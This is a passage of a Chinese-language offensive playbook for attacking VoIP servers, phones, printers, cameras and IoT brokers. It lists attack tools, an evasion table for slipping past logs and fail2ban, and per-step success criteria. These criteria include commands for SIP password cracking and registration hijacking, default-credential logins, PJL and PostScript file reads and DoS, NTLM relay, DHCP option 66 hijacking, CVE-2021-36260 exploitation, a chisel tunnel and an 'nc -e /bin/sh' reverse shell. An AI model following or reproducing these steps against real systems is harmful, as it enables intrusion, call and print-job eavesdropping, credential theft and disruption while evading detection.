| sox | <https://github.com/chirlu/sox> | G.711 裸流转 wav | 离线 |
| FreeSWITCH | <https://github.com/signalwire/freeswitch> | ESL 8021 / mod_xml_rpc 8080 攻击面 | 8021 / 8080 / 5060 |
| Asterisk | <https://github.com/asterisk/asterisk> | AMI 5038 / ARI 8088 攻击面 | 5038 / 8088 / 5060 |
| Metasploit | <https://github.com/rapid7/metasploit-framework> | `scanner/sip/*`、`voip/sip_invite_spoof` | SIP 5060 |
| tftp-hpa | <https://github.com/lzhfromustc/tftp-hpa>（镜像） | 拉话机 provisioning 文件 | TFTP 69/udp |
| dnsmasq | <https://github.com/imp/dnsmasq>（镜像） | DHCP option 66 劫持 | DHCP 67/udp |
| PRET | <https://github.com/RUB-NDS/PRET> | PJL/PS/PCL 注入、打印机文件系统读写 | 9100 / 631 / 515 |
| Praeda | <https://github.com/percx/Praeda> | 批量提取打印机配置 | 80 / 443 / 9100 |
| CUPS ipptool | <https://github.com/OpenPrinting/cups> | IPP 属性/队列读取 | IPP 631 |
| net-snmp | <https://github.com/net-snmp/net-snmp> | 打印机/摄像头 MIB 遍历与写入 | SNMP 161/udp |
| Responder | <https://github.com/lgandx/Responder> | 抓打印机/扫描件带来的 NetNTLMv2 | SMB 445 |
| Impacket (ntlmrelayx) | <https://github.com/fortra/impacket> | SMB 中继、打印机账号横向 | SMB 445 |
| cameradar | <https://github.com/Ullaakut/cameradar> | RTSP 摄像头发现 + 口令爆破 | RTSP 554 |
| python-onvif-zeep | <https://github.com/FalkTannhaeuser/python-onvif-zeep> | ONVIF 设备信息、用户表、流地址 | ONVIF 80/443 |
| ffmpeg | <https://github.com/FFmpeg/FFmpeg> | 拉流、抓帧取证 | RTSP 554 |
| libcoap (coap-client) | <https://github.com/obgm/libcoap> | CoAP 读写资源 | CoAP 5683/udp |
| aiocoap | <https://github.com/chrysn/aiocoap> | 脚本化 CoAP 批量探测 | CoAP 5683/udp |
| mosquitto | <https://github.com/eclipse-mosquitto/mosquitto> | `mosquitto_sub/pub` 全主题订阅 | MQTT 1883/8883 |
| mqtt-pwn | <https://github.com/akamai-threat-research/mqtt-pwn> | MQTT 主题发现、口令喷洒、注入 | MQTT 1883 |
| miniupnp (upnpc) | <https://github.com/miniupnp/miniupnp> | 读/加 IGD 端口映射 | UPnP 1900 / 5000 |
| miranda-upnp | <https://github.com/0x90/miranda-upnp> | UPnP 服务调用、AddPortMapping | UPnP 1900 |
| binwalk | <https://github.com/ReFirmLabs/binwalk> | 固件解包、架构识别 | 离线 |
| chisel | <https://github.com/jpillora/chisel> | 从设备侧建 SOCKS 隧道 | TCP 任意 |
| socat | <https://github.com/craSH/socat> | WS-Discovery 探针、端口转发 | UDP/TCP |
| masscan | <https://github.com/robertdavidgraham/masscan> | 全网段 5060/9100/554 快扫 | TCP/UDP |
| nmap | <https://github.com/nmap/nmap> | `sip-*`/`rtsp-url-brute`/`pjl-ready-message`/`tftp-enum` | 全端口 |
| nuclei | <https://github.com/projectdiscovery/nuclei> | 外网暴露面批量验证 | HTTP(S) |
| shodan-python | <https://github.com/achillean/shodan-python> | 外网测绘 API | — |
| censys-python | <https://github.com/censys/censys-python> | 外网测绘 API | — |

---

## 六、检测对照

| 手法 | 日志 / 流量特征 | 规避 |
|---|---|---|
| `svmap` 扫 SIP | `User-Agent: friendly-scanner`、From tag 固定、单源 5060 高频 | SIPp 自写场景换 UA，或 `-m INVITE` 打散 |
| `svwar` 枚举分机 | 同源大量 401/404 交替、CSeq 连增 | `-t 0.5` 限速、多源、只打话机不打 PBX |
| `svcrack` 爆破 | `security` 日志 `failed to authenticate` 成串、fail2ban 命中 | 走 `sipdump`+`sipcrack` 离线路线，线上零失败包 |
| REGISTER 泛洪 | 5060 上 `REGISTER` pps 突增、`sofia_reg` 401 连环 | 降 pps、混入正常 OPTIONS 心跳 |
| INVITE 泛洪 | 无 `Authorization` 的 INVITE 高频、多 Call-ID 同源 | 伪造 401 后重发的形态（带认证头） |
| 注册劫持 | 同一 AOR 两个 IP 交替注册、`Contact` 指向陌生地址 | 用原话机 UA 与端口，只改 IP |
| AMI 登录 / Originate | `manager.conf` 的 `failed to authenticate`、CDR 出现非常规被叫 | 一次成功即 `Logoff`，目标选 echo test 类号码 |
| ESL 8021 | `ClueCon` 明文、`auth` 后紧跟 `originate` | 从话机 VLAN 侧连，避开网关日志聚合 |
| mod_xml_rpc 8080 | `xml_rpc?` 查询串里出现 fs 命令、`xml_handler/../` 穿越 | 只打 `webapi` 读状态，不碰命令 handler |
| PJL `FSUPLOAD` | 9100 明文 `@PJL FS`/`LOAD`、UEL `1b 25 2d 31 32 33 34 35 58` | 夹进正常 PCL 任务、`OFFSET=` 分块、631 封装 |
| PS 死循环 | 9100 上 `{ } loop`、设备 CPU 100%、面板无响应 | 只在需要 DoS 时发，发完立即断连 |
| 打印任务窃取 | 镜像口 9100 明文 PCL、631 明文 IPP POST | 被动抓包，不产生流量 |
| Scan-to-SMB 凭据盗用 | 445 上打印机发起的 NTLM、`svc-print` 异地登录 | 只在打印机开机/扫描时被动收 |
| NTLM 中继 | 445 上短时多主机认证、`ntlmrelayx` 的 SAMR 查询 | 只中继到无签名主机，控制并发 |
| RTSP 爆破 | 554 上 401 连环、`Server: Hipcam/H264DVR` 回包 | `cameradar` 低速档、按通道错峰 |
| ONVIF 枚举 | 80 上 `GetDeviceInformation`/`GetUsers` 高频 SOAP | 先 `GetSystemDateAndTime`（多数免认证）探活 |
| CVE-2021-36260 | `/SDK/webLanguage` PUT + XML 内 `$(` | 用 `$(...)` 带外 DNS 确认，不落文件 |
| MQTT `#` 订阅 | broker 日志 `New client connected` + 单 client 订阅全主题 | 随机 client id、订阅后即断，不留 session |
| MQTT 注入 | `/set` 主题上的非设备来源 publish、继电器状态跳变 | 单主题低频、模仿设备 payload 格式 |
| DHCP option 66 劫持 | 同段出现第二个 DHCP、话机集体重注册 | `dhcp-host=` 只对目标 MAC 定向下发 |
| TFTP 拉配置 | 69/udp 的 `RRQ` 读 `*.cfg` / `SEP*.cnf.xml` | 单文件单次、避开话机集中开机时段 |
| CoAP / UPnP 探测 | 5683 上 `/.well-known/core` GET、IGD 日志新增端口映射 | 默认源端口、单资源单次，用完 `DeletePortMapping` 收回 |

---

## 判据速查表（全 26 节）

| 节 | 前置 | 成功判据 | 失败特征 |
|---|---|---|---|
| §1 发现（svmap） | 目标网段可达、UDP/5060 未被过滤、`sipvicious` 就位 | `svmap` 输出 `IP:5060 \| SIP` 行；`svmap --fp` 打出 `User-Agent`/`Server`/`Allow`/`Supported` 指纹 | `Timeout`（包被丢）、`0 results`、`Connection reset`、回 `403 Forbidden` |
| §2 扩展枚举（svwar） | §1 确认 5060 有 SIP 服务；分机号段已知（默认 100–999） | `svwar` 输出 `Extension 1001 exists`；响应码分档命中 `401/407` | 全 `404`、`403 Forbidden`（换 `-m INVITE` 仍空）、`Timeout`（fail2ban 起效）、速率过高被掐 |
| §3 密码爆破（svcrack + sipdump/sipcrack） | 存在分机（§2 命中 `401/407`）、口令字典、线上路线限速 `-t 0.5` | `svcrack` 输出 `password found: xxx`；`sipdump` 生成 dump 文件且 `sipcrack` 能解析出 hash 并跑出明文 | 全程 `Wrong password`、fail2ban 后 `Timeout`、dump 文件 0 字节、`sipcrack` 报 `no hashes found` |
| §4 呼叫劫持 / 监听 / 音频还原 | 抓到一对 401 挑战 + 带 `Authorization` 的 REGISTER，或位于话机同段的镜像口 | `tshark -r voip.pcap -q -z rtp,streams` 列出 SSRC/编码/包数/时长；`sox` 转出的 `s1.wav` 能听清人声；Wireshark `Telephony → RTP → RTP Player` 可播放 | pcap 里无 RTP 包、`rtp,streams` 为空、`sox` 出纯噪声（编码选错）、`Encrypted RTP`（SRTP） |
| §5 SIP 层攻击（SIPp 泛洪 + REGISTER 劫持 + sipsak） | 自写 `/tmp/flood.xml` 场景、`sipp` 在位；劫持需已知口令或已拿到 nonce 的 `Authorization` | `sipp ... -m 20000 -bg` 打出 `Successful call` 与 `Call Rate`，目标 5060 呼损上升；REGISTER 劫持后 `nc` 收到 `200 OK`、原话机掉线、`sipp -sn uas` 能接到该分机来电 | `401 Unauthorized`、`407 Proxy Authentication Required`、`403 Forbidden`、`500 Server Internal Error`、`503 Service Unavailable`、`Timeout` |
| §6 Asterisk / FreeSWITCH 服务面（AMI / ESL / mod_xml_rpc） | 5038 / 8021 / 8080 可达；默认口令（`admin/amp111`、`ClueCon`、`freeswitch:works`）或已爆出的口令 | AMI 返回 `Response: Success` + `Message: Authentication accepted`，`Originate` 后分机响铃；ESL `fs_cli -H ... -p ClueCon` 进提示符并 `status` 有回显；`curl -u freeswitch:works .../webapi/status` 返回 `UP` | `Response: Error` / `Message: Authentication failed`、`Access Denied`、`-ERR invalid`、`401 Unauthorized`、`Timeout` |
| §7 话机硬件：默认口令 + 配置文件凭据 | 话机 web（80/443）可达；厂商默认表已对号 | `curl -s --digest -u admin:admin http://$T/ -o page.html` 返回 200 并拿到配置页；「配置文件导出/备份」得到含 `account.1.password` / `auth_pass` / `reg.1.auth.password` 的明文 XML | `401 Unauthorized`、`403 Forbidden`、302 跳登录页、Digest 认证失败 |
| §8 从 VoIP 打到内网（TFTP / DHCP option 66 / 话机 SSRF） | 69/udp TFTP 可达或可控 DHCP（`dnsmasq`）；话机 provisioning 指向已知 | `tftp $T -c get 0015650a1b2c.cfg` 拉到非空文件且含 SIP 账号口令；option 66 下发后 `[LHOST]` 的 http 日志出现批量话机请求；话机 `Action URL` 指到自控地址后收到回连 | `Timeout`、`TFTP error: File not found`、`Access violation`、同段已有 DHCP 使 `dnsmasq` 起不来、话机回连为 0 |
| §9 检测（VoIP） | 能读 `/var/log/asterisk/security`、`full`、`freeswitch.log`、`fail2ban.log` 或镜像流量 | 日志里 `failed to authenticate` / `No matching peer found` / `Wrong password` 成串，UA 出现 `friendly-scanner` / `sundayddr` / `sipvicious`；Suricata sid 4000001 / 4000002 命中 | `security.log` 0 字节（`logger.conf` 未开 `security =>`）、两条 sid 无命中、只有正常 OPTIONS 心跳 |
| §10 打印机识别（PRET 探测 / 9100 / IPP / SNMP） | 9100/631/515/161 有开放端口；`nmap` 的 `pjl-ready-message` 可用 | 9100 端口：`nc` 连上后发 `@PJL INFO ID` 有 `@PJL` 响应；PJL `INFO ID` 返回打印机型号字符串；`python3 pret.py $T printer` 打出语言与型号；`snmpwalk ... 1.3.6.1.2.1.43.5.1.1.1` 返回 `prtGeneralPrinterName` | 无 `@PJL` 响应、`Connection refused`、`Timeout`、IPP 回 `401 Unauthorized`、SNMP `Timeout: No Response` |
| §11 PJL / PS 语言注入 | §10 确认 9100 可写且识别出 PJL | PRET `FSUPLOAD`：目标返回文件内容（如 `win.ini` 文本）；`@PJL FSDIRLIST NAME="0:\"` 打出目录项；`FSDOWNLOAD` 写入后 `FSUPLOAD` 读回同字节数 | `@PJL ERROR`、`FILE NOT FOUND`、读到 0 字节、写入后 `SIZE` 不符、只回 `rcvd` 而文件未落地 |
| §12 PostScript 攻击 | 解释器接受 PS（PRET `ps` 模式可进）、`SAFER` 关闭 | `exec payload.ps` 后 `=` 打出 `/etc/passwd` 或 `win.ini` 内容；`(w) file` 写入的文件能用 `FSUPLOAD` 读回；`{ } loop` 后面板冻结、队列堵死 | `invalidfileaccess`、`VMerror`、`syntaxerror`、`Error: /undefined`、PS 被当纯文本打印出来 |
| §13 打印任务窃取 | 镜像口或与打印机同段；`tcpdump` 可写盘 | `tcpdump -i $IFACE -A -s0 'tcp port 9100'` 抓到明文 PCL/PS，`strings` 读到合同金额/证件号；Wireshark `File → Export Objects → HTTP` 导出 PDF/JPG 原件 | 抓到全 TLS 密文（IPP over HTTPS）、`jobs.txt` 空、只有 SNMP 心跳、`HTTP/1.1 401` |
| §14 打印机凭据（LDAP / Scan-to-SMB / PJL 读配置） | web 管理面已进（§7/§10 的默认或弱口令）；`@PJL FSUPLOAD` 读权限 | `curl -s -b cookie.txt http://$T/hp/device/ldapConfig \| grep -iE 'bind\|pass'` 打出绑定 DN 与明文口令；通讯簿导出 CSV 含 `\\fileserver\scan` + `DOMAIN\svc-scan` + 口令；`FSUPLOAD` 拉到 `DeviceConfig.xml` | `401 Unauthorized`、`403 Forbidden`、页面回 `Access Denied`、通讯簿导出 0 字节、`FSUPLOAD` 回 `FILE NOT FOUND` |
| §15 横向跳板（Responder / ntlmrelayx / SNMP 写） | 打印机加域且内建 SMB 客户端（Scan-to-Folder / 固件 UNC）；`Responder`、`impacket` 在位 | `responder -I $IFACE -wv` 抓到 `NTLMv2-SSP Hash` 且 `hashcat -m 5600` 跑出明文；`ntlmrelayx.py` 打出 `Authenticated to`；`snmpset` 返回 `... = STRING: "pwned"` | `SMB signing required`（中继失败）、`STATUS_LOGON_FAILURE`、`hashcat` 全部 `Exhausted`、`snmpset` 回 `Timeout` |
| §16 Praeda 批量提取 | 网段内多台 9100/80/443 开放；`perl` 环境与 `Praeda` 就位 | `perl praeda.pl -s 10.0.0.0/24 -p 80,443,9100 -o ./praeda-out` 结束生成按 IP 命名的目录，含型号 / 序列号 / 固件版本 / 页面计数 / 地址簿 | 输出目录为空、大量 `401 Unauthorized`、`perl: module not found`、目标 `Timeout` |
| §17 检测（打印机） | 9100/631 流量可镜像；设备 syslog 指向 `udp/514` | 抓到 `@PJL FS` / `LOAD` 与 UEL `1b 25 2d 31 32 33 34 35 58`；Suricata sid 4000011 / 4000012 命中；`@PJL USTATUS` 里出现异常 `CODE=` | 只有正常 PCL 打印流、无 UEL、`CODE=` 全为 0、规则未加载（sid 无命中） |
| §18 IoT 发现（Shodan / FOFA / cameradar / ONVIF） | 测绘 API key（FOFA / Censys / Shodan）或内网可扫；`cameradar`、`socat` 在位 | `nmap -Pn -p 554,8554,37777,1883,5683 ... --open` 出 `open` 行；`cameradar -t 10.0.0.0/24 -p 554` 打出可用 RTSP 路径；WS-Discovery 探针收到 `ProbeMatches` 含 `NetworkVideoTransmitter` | 全 `filtered`、`cameradar` 报 `0 devices found`、3702 无回包（组播被挡）、API 回 `401` |
| §19 摄像头 / NVR（RTSP / ONVIF / 大华 CGI） | 有口令（默认表或爆破所得）或存在未授权 CGI | RTSP：`ffprobe -rtsp_transport tcp rtsp://...` 返回流信息（`Stream #0:0: Video: h264`）；`ffmpeg ... -t 5 shot.jpg` 出图能看清画面；ONVIF：`onvif-zeep` 的 `GetDeviceInformation` 返回型号；`magicBox.cgi?action=getSystemInfo` 返回 JSON | `RTSP/1.0 401`、`RTSP/1.0 404`、`Connection reset`、`Invalid data found when processing input`、ONVIF `SOAP Fault: Not Authorized` |
| §20 默认口令表（IoT 常用 20 条） | 登录入口已定位（`rtsp://`、`/cgi-bin/`、`/ISAPI/System/deviceInfo`、`/RPC2`、web 表单） | 表内任一组返回 200 或 `RTSP/1.0 200 OK`，进管理页或拉到流；`/ISAPI/System/deviceInfo` 打出 `deviceName` / `serialNumber` | `401 Unauthorized`、`403 Forbidden`、`RTSP/1.0 401`、连续失败后账号锁定或 `429` |
| §21 MQTT（1883 / 8883） | `mosquitto_sub` 在位、broker 可达（8883 带 `--cafile`） | MQTT `#` 订阅：`mosquitto_sub -t '#'` 持续收到消息（继电器状态、电表读数、`zigbee2mqtt/bridge/info`）；`$SYS/#` 打出 broker 指标；`/set` 发布后设备状态跳变 | MQTT `Connection Refused: not authorised`、`Connection Refused: identifier rejected`、订阅成功 0 消息、`Socket error: Connection refused` |
| §22 CoAP / UPnP | 5683/udp 或 1900/udp 可达；`coap-client`、`upnpc`/`miranda` 在位 | `coap-client -m get coap://$T/.well-known/core` 返回资源列表；`upnpc -l` 列出「外网端口 → 内网主机」映射；`AddPortMapping` 后 `upnpc -l` 出现新条目 | `4.04 Not Found`、`4.01 Unauthorized`、`timeout`、`718 ConflictInMappingEntry`、`No IGD found` |
| §23 固件 | 拿到 `firmware.bin` / `.rfu` / `.fwu` 原件；`binwalk` 在位 | `binwalk -Me fw.bin` 递归解出 `squashfs-root`；`grep -rniE 'password\|BEGIN RSA'` 在 `etc/` 打出明文口令或私钥；`binwalk -A` 打出 CPU 架构 | 解包目录为空、签名校验失败后设备拒刷、只识别到 `gzip` 无文件系统、固件为全加密 blob |
| §24 IoT 打到内网（NVR 凭据 / chisel / 双网卡） | 已有设备侧命令执行或未授权 CGI（§19）；`chisel` 可落地 | `configManager.cgi?action=getConfig&name=All` 拉出全通道 `Password` / `FTP` / `DDNS` / `SMTP` 行；`chisel client ... R:socks` 打出 `socks5 listening` 且 `proxychains` 通内网；`nc -e /bin/sh` 拿到反弹 shell | `401 Unauthorized`、`configManager` 返回空 `table`、`chisel` 连不上（`Connection refused`）、busybox 精简无 `nc -e` |
| §25 外网暴露面测绘 | FOFA / Censys API key；`nuclei` 模板已更新 | `nuclei -t http/cves/ -severity critical,high` 出 `[cve-2021-36260] ... [high]` 命中行；端口组合命中 `554+8000+37777`（国产 NVR）/ `9100+631+515`（复合机）/ `5060+5061+8088`（IPPBX 带 web 面） | 结果 0 条、API 回 `401` / `403`、目标全 `filtered`、WAF 挑战页挡住（`403 Forbidden`） |
| §26 最弱一环优先级 | 前面各节的探测结果已汇总，每个面至少一次只读验证 | 按「只读 > 只写一个字节 > 触发呼叫 > 重启设备 > 爆破」推进，P0 两项（MQTT `#` 订阅、9100 `FSUPLOAD`）至少一项出实料（设备状态或宿主卷文件）；单次动作后设备日志无新增告警 | 只读档全空（MQTT 无消息 + `FSUPLOAD` 无回包）、一动设备就重启（噪声超预算）、读档被 `401` / `403` 连环挡住 |
